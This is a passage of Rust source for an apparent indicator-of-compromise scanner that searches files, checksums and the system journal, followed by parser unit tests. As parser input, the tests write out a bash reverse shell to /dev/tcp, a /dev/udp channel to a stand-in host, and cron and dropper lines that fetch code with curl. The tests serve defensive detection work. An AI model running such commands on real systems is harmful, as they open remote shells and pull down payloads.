                    if !text && (!names || !self.programs() || place.look == Look::Logs) {
                        continue;
                    }
                    match self.through(place, &p, text, below, &mut links) {
                        Some((at, m)) if m.is_dir() => {
                            todo.push_back(at);
                            continue;
                        }
                        Some((at, m)) => {
                            if names {
                                each(&at);
                            }
                            (at, m)
                        }
                        None => continue,
                    }
                } else if sums || text {
                    match std::fs::symlink_metadata(&p) {
                        Ok(m) => (p, m),
                        Err(e) => {
                            self.missed().unread(shown(self.root, &p), &e);
                            continue;
                        }
                    }
                } else {
                    continue;
                };
                if (sums || text) && m.is_file() && m.len() > 0 {
                    let (first, text) = if m.nlink() < 2 && !t.is_symlink() { (true, text) } else { still(seen, &m, text) };
                    if sums && first || text {
                        out.push(Entry { len: m.len(), id: (m.dev(), m.ino()), path: p, sums: sums && first, text });
                    }
                }
            }
        }
        if links > place.links {
            self.missed().cut.push(format!("{}: {} links, past the {} followed there", shown(self.root, &place.dir), links - place.links, place.links));
        }
        // in the order on the disk, but the large ones first, so that nobody waits for the last of them; where
        // the share doesn't do for all, the smallest first, so that a few large ones don't use it up
        if out.iter().map(|e| e.len).fold(0, u64::saturating_add) <= place.most {
            out.sort_by_key(|e| (e.len < TEXT_MAX, e.id));
        } else {
            out.sort_by_key(|e| e.len);
        }
        had.then_some(out)
    }

    /// Names or checksums are looked for.
    fn programs(&self) -> bool {
        !self.names.is_empty() || !self.sums.is_empty()
    }

    /// The files of every place: `name` says what is found by a name.
    fn files(&self, s: &mut Sweep, name: &dyn Fn(&Indicator, String) -> Match) {
        let (mut n, mut texts, mut searches) = (0, 0, 0);
        let mut seen = Seen::new();
        let (mut for_programs, mut for_text): (Vec<&str>, Vec<&str>) = (Vec::new(), Vec::new());
        for place in &self.places {
            let programs = self.programs() && place.look != Look::Logs;
            let text = !self.texts.list.is_empty() && !matches!(place.look, Look::Programs | Look::Top);
            if !programs && !text {
                continue;
            }
            let files = self.walk(place, &mut seen, &mut |p| {
                n += usize::from(programs);
                if let Some(i) = p.file_name().and_then(|f| f.to_str()).and_then(|f| self.names.get(&f.to_ascii_lowercase())) {
                    s.matches.push(name(i, shown(self.root, p)));
                }
            });
            let Some(files) = files else { continue };
            for (on, v) in [(programs, &mut for_programs), (text, &mut for_text)] {
                if on && !v.contains(&place.name) {
                    v.push(place.name);
                }
            }
            let f = side_by_side(&files, &|e, f| {
                if let Err(err) = self.look(place, e, f) {
                    self.missed().unread(shown(self.root, &e.path), &err);
                }
            });
            s.matches.extend(f.matches);
            texts += f.texts;
            searches += f.searches;
            let over = place.over.load(Ordering::Relaxed);
            if over > 0 {
                self.missed().cut.push(format!("{}: {over} file{}, past the {} read there", shown(self.root, &place.dir), if over == 1 { "" } else { "s" }, fmt_bytes(place.most)));
            }
        }
        // (/usr/lib/modules is in /usr/lib)
        let in_these = |v: &[&str]| format!("in {}", v.iter().filter(|p| !v.iter().any(|o| p.strip_prefix(o).is_some_and(|r| r.starts_with('/')))).copied().collect::<Vec<_>>().join(", "));
        if self.programs() {
            s.looked.push(("files".into(), n, in_these(&for_programs)));
        }
        if !self.texts.list.is_empty() {
            let note = if searches > 0 { format!("; earlier searches like this one, in histories and logs, aren't finds: {searches}") } else { String::new() };
            s.looked.push(("configurations, start-up entries, histories, logs".into(), texts, format!("{}; compressed logs aren't read{note}", in_these(&for_text).replace(HOMES, "the hidden files of the homes"))));
        }
    }

    /// One file: its checksums, and what its text has, in one reading. A program isn't read for its text.
    fn look(&self, place: &Place, e: &Entry, f: &mut Finds) -> io::Result<()> {
        let Finds { matches, texts, searches, room } = f;
        let mut text = e.text && !self.own.contains(&e.id);
        let mut sums = e.sums;
        let mut hit = |v: &[&Indicator]| matches.extend(v.iter().map(|i| found(i, shown(self.root, &e.path), "a file with this checksum", Level::Alert)));
        if sums && let Some(v) = self.ran.get(&e.id) {
            hit(v);
            sums = false;
        }
        if sums && e.len > FILE_MAX {
            return Err(io::Error::other(format!("larger than {}", fmt_bytes(FILE_MAX))));
        }
        if !text && !sums || sums && !place.spend(e.len) {
            return Ok(());
        }
        let mut file = hash::open_quietly(&e.path)?;
        room.resize(e.len.min(PIECE as u64) as usize, 0);
        let n = fill(&mut file, room)?;
        room.truncate(n);
        let mut whole = n < PIECE || n as u64 == e.len;
        if text && no_text(room) {
            text = false;
        }
        if text && !whole && e.len > TEXT_MAX && place.look != Look::Logs {
            text = false;
            if reads_like_text(room) {
                Missed::one(&mut self.missed().long, || shown(self.root, &e.path));
            }
        }
        // the list, or a copy of it
        if text && !room.is_empty() && e.len == self.source.len() as u64 && self.source.starts_with(room) {
            file.by_ref().take(e.len - n as u64).read_to_end(room)?;
            whole = true;
            text = room != self.source;
        }
        if !text && !sums || whole && !sums && !place.spend(room.len() as u64) {
            return Ok(());
        }
        let which = if sums { self.which } else { [false; 3] };
        let mut lines = text.then(|| Lines::new(self, place, &e.path));
        *texts += usize::from(text);
        let sum = if whole {
            if let Some(l) = &mut lines {
                l.block(room);
            }
            if sums { hash::sums_of(&mut &room[..], u64::MAX, which, |_| Ok(()))? } else { hash::Sums::default() }
        } else {
            // a checksum is that of the holes too
            let at = n as u64;
            let mut rest: Box<dyn Read> = if sums { Box::new(file.take(e.len - at)) } else { Box::new(Dense { f: file, at, known: 0, end: e.len }) };
            let (mut blocks, mut past) = (Blocks::default(), false);
            let r = hash::sums_of(&mut (&room[..]).chain(&mut rest), u64::MAX, which, |b| {
                if let Some(l) = &mut lines {
                    past = !sums && !place.spend(b.len() as u64);
                    if past {
                        return Err(io::Error::other("past its share"));
                    }
                    blocks.add(b, &mut |b| l.block(b));
                }
                Ok(())
            });
            if let Some(l) = &mut lines {
                blocks.end(&mut |b| l.block(b));
            }
            // (what it had until then counts)
            if past { hash::Sums::default() } else { r? }
        };
        hit(&self.known(&sum));
        if let Some(l) = lines {
            *searches += l.end(&e.path, matches);
        }
        Ok(())
    }

    /// The journal, the newest entries first, as far as ten minutes go.
    fn journal(&self, s: &mut Sweep) {
        use std::process::{Command, Stdio};
        let bin = crate::util::bin_path;
        let run = Command::new(bin("timeout")).arg("600").arg(bin(JOURNAL[0])).args(&JOURNAL[1..]).env("LC_ALL", "C.UTF-8").stdin(Stdio::null()).stdout(Stdio::piped()).stderr(Stdio::null()).spawn();
        let mut run = match run {
            Ok(r) => r,
            Err(e) => return self.missed().cut.push(format!("the journal ({e})")),
        };
        let mut n = 0;
        let mut by: BTreeMap<&Indicator, (usize, String)> = BTreeMap::new();
        let mut entries = |b: &[u8]| {
            for l in b.split(|c| *c == b'\n').filter(|l| !l.is_empty()) {
                n += 1;
                if !self.texts.may_be_shown(l) {
                    continue;
                }
                let l = String::from_utf8_lossy(l);
                if !logged_search(&l) {
                    for i in self.texts.in_line(&l) {
                        by.entry(i).or_insert_with(|| (0, told(&without_sequences(&l), false))).0 += 1;
                    }
                }
            }
        };
        let read = run.stdout.take().map_or(Ok(()), |mut out| {
            let mut blocks = Blocks::default();
            let r = hash::sums_of(&mut out, u64::MAX, [false; 3], |b| { blocks.add(b, &mut entries); Ok(()) });
            blocks.end(&mut entries);
            r.map(|_| ())
        });
        // (124: timeout(1) stopped it)
        match (read, run.wait()) {
            (Ok(()), Ok(w)) if w.success() => {}
            (Ok(()), Ok(w)) if w.code() == Some(124) => self.missed().cut.push(format!("the older part of the journal: only its newest {n} entries could be read in ten minutes")),
            _ => self.missed().cut.push("the journal, or a part of it: journalctl failed".into()),
        }
        s.matches.extend(by.into_iter().map(|(i, (k, l))| found(i, "journal".into(), &several(k, "entries, the newest", &l), Level::Review)));
        s.looked.push(("journal entries".into(), n, String::new()));
    }
}

/// What a find says of a package's file.
const NOT_IN_TEXTS: &str = "so texts that name it aren't listed";

/// Look for what is wanted, everywhere. What a package installed here is looked for like anything else, as a
/// package can be the intruder's: it is a find to review, with the package's name. Only the texts aren't
/// searched for it, where the package's own settings and logs name it.
pub fn sweep(ctx: &Ctx, want: Wanted) -> Sweep {
    let Wanted { list, mut ordinary, source } = want;
    let mut s = Sweep { indicators: list.iter().cloned().collect(), ..Sweep::default() };
    if list.is_empty() {
        s.not_looked_for = ordinary.into_iter().collect();
        return s;
    }
    let root = &ctx.root;
    let homes = homes(root);
    let theirs = names_of_packages(ctx, &list);
    // the paths that are here, ~/x below every home
    let mut in_texts: Vec<Indicator> = list.iter().filter(|i| !matches!(i.kind, Kind::Md5 | Kind::Sha1 | Kind::Sha256) && !(i.kind == Kind::Name && theirs.contains_key(&i.value.to_ascii_lowercase()))).cloned().collect();
    for i in list.iter().filter(|i| i.kind == Kind::Path) {
        let paths = match i.value.strip_prefix("~/") {
            Some(r) => homes.iter().map(|h| format!("{}/{r}", shown(root, h))).collect(),
            None => vec![i.value.clone()],
        };
        for p in paths.into_iter().filter(|p| std::fs::symlink_metadata(super::file::on_disk(root, p)).is_ok()) {
            if let Some(pkg) = package_of(ctx, &p) {
                s.matches.push(found(i, p, &format!("this path is here; the package {pkg} installed it, {NOT_IN_TEXTS}"), Level::Review));
                in_texts.retain(|x| x != i);
            } else {
                s.matches.push(found(i, p, "this path is here", Level::Alert));
            }
        }
    }
    // (~/x is /x there)
    let short = |i: &Indicator| i.kind != Kind::Network && i.value.trim_start_matches('~').len() < 4;
    for i in in_texts.extract_if(.., |i| short(i)) {
        ordinary.insert(i.value, "in texts, as it is too short for that".into());
    }
    let sums: HashMap<&str, &Indicator> = list.iter().filter(|i| matches!(i.kind, Kind::Md5 | Kind::Sha1 | Kind::Sha256)).map(|i| (i.value.as_str(), i)).collect();
    let (places, links) = places(root, &homes);
    let mut search = Search {
        root,
        which: [Kind::Md5, Kind::Sha1, Kind::Sha256].map(|k| sums.values().any(|i| i.kind == k)),
        sums,
        names: list.iter().filter(|i| i.kind == Kind::Name).map(|i| (i.value.to_ascii_lowercase(), i)).collect(),
        texts: Texts::of(in_texts, homes.iter().map(|h| shown(root, h)).chain(super::homes(root)).collect()),
        homes,
        places,
        source: &source,
        list: String::from_utf8_lossy(&source).into_owned(),
        own: (0..3).filter_map(|fd| std::fs::metadata(format!("/proc/self/fd/{fd}")).ok()).filter(|m| m.is_file()).map(|m| (m.dev(), m.ino())).collect(),
        ran: HashMap::new(),
        missed: Mutex::default(),
    };
    for (p, at) in links.iter().filter(|_| !search.texts.list.is_empty()) {
        if !at.as_ref().is_some_and(|at| search.covered(at, true)) {
            Missed::one(&mut search.missed().links, || shown(root, p));
        }
    }
    if root.is_real() {
        search.ran = search.running(&mut s);
    }
    search.files(&mut s, &|i, p| {
        let pkg = theirs.contains_key(&i.value.to_ascii_lowercase()).then(|| package_of(ctx, &p)).flatten();
        let whose = pkg.map_or(String::new(), |pkg| format!("; the package {pkg} installed it, {NOT_IN_TEXTS}"));
        found(i, p, &format!("a file with this name{whose}"), Level::Review)
    });
    if !search.texts.list.is_empty() && root.is_real() && ctx.have("journalctl") && ["/var/log/journal", "/run/log/journal"].iter().any(|d| !root.list(d).is_empty()) {
        search.journal(&mut s);
    }
    for (name, pkg) in &theirs {
        // (unless a find says so)
        if let Some(i) = search.names.get(name).filter(|i| !s.matches.iter().any(|m| m.indicator == ***i && m.what.contains(NOT_IN_TEXTS))) {
            ordinary.insert(i.value.clone(), format!("in texts, as the package {pkg} has a file of this name: give the whole path to look for one"));
        }
    }
    s.not_looked_for = ordinary.into_iter().collect();
    s.left_out = search.missed.into_inner().unwrap_or_else(|e| e.into_inner()).told();
    s.matches.sort_by(|a, b| a.level.cmp(&b.level).then_with(|| a.indicator.cmp(&b.indicator)).then_with(|| a.place.cmp(&b.place)));
    s.matches.dedup();
    if s.matches.len() > FINDS {
        s.left_out.push(format!("the rest of {} finds: the first {FINDS} are listed", s.matches.len()));
        s.matches.truncate(FINDS);
    }
    s
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::distro::Family;
    use crate::fsys::Root;

    fn ind(t: &str) -> Vec<(Kind, String)> {
        parse(t).list.into_iter().map(|i| (i.kind, i.value)).collect()
    }

    fn texts(t: &str) -> Texts {
        Texts::of(parse(t).list.into_iter().collect(), vec!["/var/www".into()])
    }

    #[test]
    fn a_quick_look_misses_nothing() {
        let n = texts("203.0.113.9 Evil-Host.net /etc/x.d/job hxxp://a.b.test/x stage2.sh hxxp://t.me/x");
        assert!(!n.any);
        for l in ["ssh to 203.0.113.9 now", "x EVIL-host.NET.", "cat /etc/x.d/job", "GET HTTP://A.B.test/x", "sh STAGE2.sh", "T.me", "grün evil-host.net grün"] {
            assert!(n.may_be_in(l.as_bytes()) && !n.in_line(l).is_empty(), "{l}");
        }
        assert!(!n.may_be_in(b"203.0.113.8 evil host /etc/x.d") && !n.may_be_in(b""));
        // one alone, wherever it stands
        let one = texts("Evil-Host.net");
        assert!(one.step == 8 && n.step == 1);
        for i in 0..20 {
            let l = format!("{}evil-host.net x evil-HOST.net", " ".repeat(i));
            assert_eq!(one.all_in(l.as_bytes()).collect::<Vec<_>>(), [(0, i, i + 13), (0, i + 16, i + 29)]);
        }
        // these can be written in many ways
        for (t, l) in [("203.0.113.0/24", "x203.0.113.7:80"), ("203.0.0.0/13", "203.7.1.1"), ("2001:db8::9", "[2001:0DB8:0:0::0009]:443"), ("2001:db8::/32", "2001:DB8:1::"), ("10.64.0.0/10", "to 10.65.0.1")] {
            assert!(texts(t).may_be_in(l.as_bytes()), "{t}");
            assert!(texts(t).may_be_in(b"20.30.112.1 201:db8::9") == (t == "10.64.0.0/10"), "{t}");
        }
    }

    /// A list of thousands that start and end alike, on a line made of nothing but them: every one is found,
    /// and no four bytes of the line are compared with more than a few of the list.
    #[test]
    fn a_long_list_and_a_long_line() {
        let list: String = (0..20_000).map(|i| format!("www.h{i}.evil-host.net 211.{}.{}.9 http://p{i}.evil-host.net/x\n", i / 250, i % 250)).collect();
        let t = texts(&list);
        assert_eq!((t.list.len(), t.in_line(&list).len()), (80_000, 80_000));
        let most = t.by.iter().map(Vec::len).max().unwrap();
        assert!(most < 100, "{most}");
    }

    #[test]
    fn what_a_copied_report_brings_along_stays_out() {
        let v = parse("ev\u{200b}il-host.net and /etc/x.d/job\u{1b}[31mred\u{7}");
        let v: Vec<&str> = v.list.iter().map(|i| i.value.as_str()).collect();
        assert!(v.contains(&"evil-host.net") && v.contains(&"/etc/x.d/job"), "{v:?}");
        assert!(v.iter().all(|x| !x.chars().any(char::is_control)));
    }

    #[test]
    fn indicators_from_a_report_s_text() {
        let t = "The loader (sha256: 9F86D081884C7D659A2FEAA0C55AD015A3BF4F1B2B0B822CD15D6C15B0F00A08) connects to hxxps://cdn[.]evil-site[.]net/a.bin,\nthen to 203.0.113[.]9:4444 and 198.51.100.0/24. It writes /usr/lib/.x/run.sh and drops kworker.elf.\n# comment 192.0.2.1\nSee https://attack.mitre.org/x T1059.004, version 1.2.3, e.g. foo.";
        let i = ind(t);
        for (k, v) in [
            (Kind::Sha256, "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"),
            (Kind::Url, "https://cdn.evil-site.net/a.bin"),
            (Kind::Ip, "203.0.113.9"),
            (Kind::Network, "198.51.100.0/24"),
            (Kind::Path, "/usr/lib/.x/run.sh"),
            (Kind::Name, "kworker.elf"),
        ] {
            assert!(i.contains(&(k, v.to_string())), "{k:?} {v} in {i:?}");
        }
        assert!(!i.iter().any(|(_, v)| v.contains("192.0.2.1") || v == "T1059.004" || v == "1.2.3" || v == "e.g"), "{i:?}");
        assert_eq!(ind("evil.example 127.0.0.1 0.0.0.0/0 /etc/ md5:d41d8cd98f00b204e9800998ecf8427e 2001:db8::1 example.com"), [(Kind::Ip, "2001:db8::1".to_string()), (Kind::Domain, "evil.example".into())]);
        for t in ["", "://", "/", ".", "..", "[.]", "a.", ".b", "-.-", "http://", "1/2", "::/0", ":::"] {
            parse(t);
        }
    }

    /// What reports hold, in the ways they write it: the whole list that comes of each.
    #[test]
    fn every_way_to_write_one() {
        use Kind::{Domain as D, Ip, Md5, Name as N, Network as Net, Path as P, Sha1, Sha256, Url as U};
        let v6 = "2001:db8::9";
        let table: &[(&str, &[(Kind, &str)])] = &[
            // an address with a port, a path, a scheme, brackets
            ("203.0.113.9", &[(Ip, "203.0.113.9")]),
            ("203.0.113.9:8080", &[(Ip, "203.0.113.9")]),
            ("C2: 203.0.113[.]9:443.", &[(Ip, "203.0.113.9")]),
            ("203[.]0[.]113[.]9", &[(Ip, "203.0.113.9")]),
            ("203.0.113[.9", &[(Ip, "203.0.113.9")]),
            ("203.0.113.9[:]4444/tcp", &[(Ip, "203.0.113.9")]),
            ("203.0.113.9:443/x", &[(Ip, "203.0.113.9"), (U, "203.0.113.9:443/x")]),
            ("203.0.113.9/gate.php", &[(Ip, "203.0.113.9"), (U, "203.0.113.9/gate.php")]),
            ("hxxp://203.0.113.9/a", &[(Ip, "203.0.113.9"), (U, "http://203.0.113.9/a")]),
            ("tcp://203.0.113.9:4444", &[(Ip, "203.0.113.9"), (U, "tcp://203.0.113.9:4444")]),
            ("(203.0.113.9)", &[(Ip, "203.0.113.9")]),
            ("dst=203.0.113.9:443", &[(Ip, "203.0.113.9")]),
            ("ip:203.0.113.9", &[(Ip, "203.0.113.9")]),
            ("ssh root@203.0.113.9", &[(Ip, "203.0.113.9")]),
            ("scp x root@203.0.113.9:/tmp", &[(Ip, "203.0.113.9")]),
            ("\u{201c}203.0.113.9\u{201d}", &[(Ip, "203.0.113.9")]),
            ("::ffff:203.0.113.9", &[(Ip, "203.0.113.9")]),
            (v6, &[(Ip, v6)]),
            ("[2001:db8::9]:443", &[(Ip, v6)]),
            ("hxxp://[2001:db8::9]:8080/x", &[(Ip, v6), (U, "http://[2001:db8::9]:8080/x")]),
            ("203.0.113.0/24", &[(Net, "203.0.113.0/24")]),
            ("203.0.113[.]0/24", &[(Net, "203.0.113.0/24")]),
            ("10.3.4.0/24", &[(Net, "10.3.4.0/24")]),
            ("2001:db8::/32", &[(Net, "2001:db8::/32")]),
            // a domain
            ("evil-host.net", &[(D, "evil-host.net")]),
            ("It asks Evil-Host.NET.", &[(D, "evil-host.net")]),
            ("evil[.]example", &[(D, "evil.example")]),
            ("evil(.)example", &[(D, "evil.example")]),
            ("evil{.}example", &[(D, "evil.example")]),
            ("evil[dot]example", &[(D, "evil.example")]),
            ("evil (dot) example-bad", &[]),
            ("evil [.] example", &[(D, "evil.example")]),
            ("evil\\.example", &[(D, "evil.example")]),
            ("evil[.example", &[(D, "evil.example")]),
            ("evil.example:8443", &[(D, "evil.example")]),
            ("evil[.]example[:]8443", &[(D, "evil.example")]),
            ("panel[.]example-bad[.]com/gate.php", &[(D, "panel.example-bad.com"), (U, "panel.example-bad.com/gate.php")]),
            ("evil.example/x/y", &[(D, "evil.example"), (U, "evil.example/x/y")]),
            ("a.b.evil.top/x?id=1&k=v", &[(D, "a.b.evil.top"), (U, "a.b.evil.top/x?id=1&k=v")]),
            ("hxxps[:]//evil[.]example/a.bin", &[(D, "evil.example"), (U, "https://evil.example/a.bin")]),
            ("hXXp[://]evil[.]example", &[(D, "evil.example"), (U, "http://evil.example")]),
            ("h**p://evil.example/x", &[(D, "evil.example"), (U, "http://evil.example/x")]),
            ("fxp://evil.example/x", &[(D, "evil.example"), (U, "ftp://evil.example/x")]),
            ("stratum+tcp://pool.evil.example:3333", &[(D, "pool.evil.example"), (U, "stratum+tcp://pool.evil.example:3333")]),
            ("{\"url\":\"http:\\/\\/evil.example\\/x\"}", &[(D, "evil.example"), (U, "http://evil.example/x")]),
            ("[evil.example](https://evil.example/x)", &[(D, "evil.example"), (U, "https://evil.example/x")]),
            ("xyz0123.onion", &[(D, "xyz0123.onion")]),
            ("xn--80ak6aa92e.xn--p1ai", &[(D, "xn--80ak6aa92e.xn--p1ai")]),
            ("evil.run", &[(D, "evil.run")]),
            ("It asks evil.run:8443 first", &[(D, "evil.run")]),
            ("and evil.events/x then", &[(D, "evil.events"), (U, "evil.events/x")]),
            ("then evil.top and evil.ru answer", &[(D, "evil.ru"), (D, "evil.top")]),
            ("- 1.2.3.4", &[(Ip, "1.2.3.4")]),
            ("at 1.2.3.4:80, 10.0.0.5 and 1[.]2[.]3[.]5", &[(Ip, "1.2.3.4"), (Ip, "1.2.3.5"), (Ip, "10.0.0.5")]),
            ("PATH=/tmp/.x/bin:/usr/bin", &[(P, "/tmp/.x/bin")]),
            ("t.me/evilchannel", &[(D, "t.me"), (U, "t.me/evilchannel")]),
            ("evil.pl/gate.php", &[(D, "evil.pl"), (U, "evil.pl/gate.php")]),
            ("evil[.]sh", &[(D, "evil.sh"), (N, "evil.sh")]),
            ("hxxps://github.com/evil/tool", &[(U, "https://github.com/evil/tool")]),
            ("domain=evil.example,ip=203.0.113.9", &[(Ip, "203.0.113.9"), (D, "evil.example")]),
            // checksums, files, paths
            ("098f6bcd4621d373cade4e832627b4f6:drop.bin", &[(Md5, "098f6bcd4621d373cade4e832627b4f6"), (N, "drop.bin")]),
            ("md5:098f6bcd4621d373cade4e832627b4f6", &[(Md5, "098f6bcd4621d373cade4e832627b4f6")]),
            ("SHA-1=A94A8FE5CCB19BA61C4C0873D391E987982FBBD3", &[(Sha1, "a94a8fe5ccb19ba61c4c0873d391e987982fbbd3")]),
            ("9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08  drop.bin", &[(Sha256, "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"), (N, "drop.bin")]),
            ("it drops kworker.elf, stage2.sh and payload[.]exe", &[(N, "kworker.elf"), (N, "payload.exe"), (N, "stage2.sh")]),
            ("a hidden .x.sh", &[(N, ".x.sh")]),
            ("/tmp/x", &[(P, "/tmp/x")]),
            ("/usr/lib/.x/run.sh:", &[(P, "/usr/lib/.x/run.sh")]),
            ("/dev/shm/.k/kswapd0", &[(P, "/dev/shm/.k/kswapd0")]),
            ("/etc/cron.d/x:3:* * * * * root curl 203.0.113.9/a", &[(Ip, "203.0.113.9"), (U, "203.0.113.9/a"), (P, "/etc/cron.d/x")]),
            ("/etc/ld.so.preload names /usr/lib/evil.so", &[(P, "/etc/ld.so.preload"), (P, "/usr/lib/evil.so")]),
            // a first part of one letter, or one that programs use too; everything below a site
            ("C2 server: t.evil-host.net and s.evil.top", &[(D, "s.evil.top"), (D, "t.evil-host.net")]),
            ("domain,c.evil-host.net,C2", &[(D, "c.evil-host.net")]),
            ("net.evil-host.com", &[(D, "net.evil-host.com")]),
            ("java.evil-host.com:443 answers", &[(D, "java.evil-host.com")]),
            ("it asks *.evil-host.net and .evil-host.com", &[(D, "evil-host.com"), (D, "evil-host.net")]),
            ("x.com", &[(D, "x.com")]),
            ("Evil-Host.Com", &[(D, "evil-host.com")]),
            // a shell's own connection
            ("bash -i >&/dev/tcp/203.0.113.77/443 0>&1", &[(Ip, "203.0.113.77")]),
            ("exec 3<>/dev/udp/evil-host.net/53", &[(D, "evil-host.net")]),
            // in a pattern, a table, a list, and behind a label
            ("[domain-name:value = 'evil-bank.sbs' AND ipv4-addr:value = \"5.2.3.4\"]", &[(Ip, "5.2.3.4"), (D, "evil-bank.sbs")]),
            ("evil-bank.sbs,domain,C2", &[(D, "evil-bank.sbs")]),
            ("7,5.2.3.4,ip", &[(Ip, "5.2.3.4")]),
            ("| evil-bank.live | C2 server | 5.2.3.4 |", &[(Ip, "5.2.3.4"), (D, "evil-bank.live")]),
            ("5.2.3.4|443", &[(Ip, "5.2.3.4")]),
            ("Domains: evil.live, evil.host; evil.run", &[(D, "evil.host"), (D, "evil.live"), (D, "evil.run")]),
            ("it talks to the domain evil.live or ip=5.2.3.4", &[(Ip, "5.2.3.4"), (D, "evil.live")]),
            ("Dropped by release 203[.]0[.]113[.]9", &[(Ip, "203.0.113.9")]),
            ("File: payload.dat, made on Monday", &[(N, "payload.dat")]),
            ("evil.service", &[(N, "evil.service")]),
            // notes, ports and checksums behind it
            ("evil-host[.]com[1] and 203.0.113[.]9[2][a], hxxp://evil-host2[.]com/a[3].", &[(Ip, "203.0.113.9"), (D, "evil-host.com"), (D, "evil-host2.com"), (U, "http://evil-host2.com/a")]),
            ("at 203.0.113.9:4444-4450 or 203.0.113.8:https", &[(Ip, "203.0.113.8"), (Ip, "203.0.113.9")]),
            ("203.0.113.9/80", &[(Ip, "203.0.113.9"), (U, "203.0.113.9/80")]),
            ("evil[.]example:https", &[(D, "evil.example")]),
            ("evil.example:443:tcp", &[(D, "evil.example")]),
            ("payload.elf:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08", &[(Sha256, "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"), (N, "payload.elf")]),
            ("C2:2001:db8::9", &[(Ip, v6)]),
            ("evil.example=203.0.113.9", &[(Ip, "203.0.113.9"), (D, "evil.example")]),
            // as Markdown and JSON write it
            ("evil\\[.\\]host-bad\\[.\\]com and hxxp\\[:\\]//evil2\\[.\\]com/a", &[(D, "evil.host-bad.com"), (D, "evil2.com"), (U, "http://evil2.com/a")]),
            ("{\"text\":\"C2 at evil-host.com\\n203.0.113.8\\nevil-host\\u002einfo\"}", &[(Ip, "203.0.113.8"), (D, "evil-host.com"), (D, "evil-host.info")]),
            ("\"C:\\Temp\\nc.exe\"", &[(N, "nc.exe")]),
            ("at 2001:db8[::]9 and hxxp://[2001:db8:1[::]9]/x", &[(Ip, "2001:db8:1::9"), (Ip, v6), (U, "http://[2001:db8:1::9]/x")]),
            // ranges, and what stands in front or behind
            ("from 203.0.113.1-203.0.113.50 or 198.51.100.7-9", &[(Ip, "198.51.100.7"), (Ip, "203.0.113.1"), (Ip, "203.0.113.50")]),
            ("-evil.example \u{2192}evil.top #203.0.113.9 evil.run- **evil.live**", &[(Ip, "203.0.113.9"), (D, "evil.example"), (D, "evil.top")]),
            ("then ./stage2.sh and ../x/kinsing ran", &[(N, "kinsing"), (N, "stage2.sh")]),
            ("payload/drop.sh", &[(N, "drop.sh")]),
            // letters of its own, and files for many machines
            ("bücher-bad.com", &[(D, "bücher-bad.com")]),
            ("it drops mirai.x86, sora.arm7 and bins.mips next to libymv.so.3", &[(N, "bins.mips"), (N, "libymv.so.3"), (N, "mirai.x86"), (N, "sora.arm7")]),
            // directories, homes and spaces
            ("in /dev/shm/.evil/ and /tmp/.X11/", &[(P, "/dev/shm/.evil"), (P, "/tmp/.X11")]),
            ("~/.config/htop/defunct, $HOME/.x/a and ${HOME}/b", &[(P, "~/.config/htop/defunct"), (P, "~/.x/a"), (P, "~/b")]),
            ("the dropper '/tmp/my evil.sh' ran", &[(P, "/tmp/my"), (P, "/tmp/my evil.sh"), (N, "evil.sh")]),
            ("then /tmp/my\\ evil.sh ran", &[(P, "/tmp/my evil.sh")]),
            ("'/bin/sh -c /tmp/x.sh'", &[(P, "/tmp/x.sh")]),
            ("/evilx.elf", &[(P, "/evilx.elf")]),
        ];
        assert!(table.len() >= 60);
        for (t, want) in table {
            assert_eq!(ind(t), want.iter().map(|(k, v)| (*k, v.to_string())).collect::<Vec<_>>(), "{t}");
        }
        // the text of the review that brought this up
        let got = ind("The dropper runs curl hxxp://evil[.]example/a > /dev/null, writes to /dev/tcp/203.0.113.9/443 with /bin/bash and adds a user to /etc/passwd. C2: panel[.]example-bad[.]com/gate.php and panel2.example-bad.com:8443");
        assert_eq!(got.iter().map(|(_, v)| v.as_str()).collect::<Vec<_>>(), ["203.0.113.9", "evil.example", "panel.example-bad.com", "panel2.example-bad.com", "http://evil.example/a", "panel.example-bad.com/gate.php"]);
    }

    /// The lines of real reports: what is looked for of each, and what is named as left out. What somebody has in
    /// brackets, behind a scheme, alone on a line or in a cell, or as the value of a key is meant; a word in a
    /// sentence, in quotes or not, and a key are only words.
    #[test]
    fn how_a_report_is_read() {
        let table: &[(&str, &[&str], &[&str])] = &[
            // the sentences of an advisory
            ("The intruder cleans \"access.log\" and 'error.log' afterwards, and 'cron.service' restarts.", &[], &["access.log", "cron.service", "error.log"]),
            ("The file \"payload.dat\" was dropped next to \"loader.dat\" and `os.path`.", &["payload.dat"], &["loader.dat", "os.path"]),
            ("It calls 'asyncio.run' from \u{201c}main.py\u{201d} and the site \"evil.run\": it answers.", &[], &["asyncio.run", "evil.run", "main.py"]),
            ("\"access.log\", \"error.log\", \"mail.log\" and `syslog.conf` are emptied.", &[], &["access.log", "error.log", "mail.log", "syslog.conf"]),
            ("He said: \"access.log\" is empty, see <code>error.log</code>, `mail.log`,`kern.log`", &[], &["access.log", "error.log", "kern.log", "mail.log"]),
            ("The dropper was saved as ~/run.sh and asks evil-bank[.]com or hxxp://evil[.]run/a.", &["evil-bank.com", "evil.run", "http://evil.run/a", "~/run.sh"], &[]),
            ("this file: nginx.conf, or C2: 203.0.113.250, version 1.2.3.4", &["203.0.113.250"], &["1.2.3.4", "nginx.conf"]),
            ("Note: \"nginx.conf\"", &[], &["nginx.conf"]),
            ("Log: access.log", &[], &["access.log"]),
            ("Summary", &[], &[]),
            ("IOCs:", &[], &[]),
            ("QmFzZTY0IGlzIG5vdCBhbiBpbmRpY2F0b3IgYXQgYWxsLCBvbmx5IGEgbGluZQ==", &[], &[]),
            ("seen at evil[.]12 once", &[], &["evil.12"]),
            // Windows, and JSON
            ("The dropper is \"D:\\backup\\run.exe\" or \"C:\\nc.exe\" there", &["nc.exe", "run.exe"], &[]),
            ("\"D:\\backup\\run.exe\"", &["run.exe"], &[]),
            ("then \"%TEMP%\\run.exe\" starts", &["run.exe"], &[]),
            ("{\"path\":\"D:\\\\backup\\\\run.exe\"}", &["run.exe"], &[]),
            // (either can be meant)
            ("The dropper is \"tmp\\nc.exe\" there", &["c.exe", "nc.exe"], &[]),
            // a table of Markdown, and one of HTML
            ("| `evil-bank.live` | C2 |", &["evil-bank.live"], &[]),
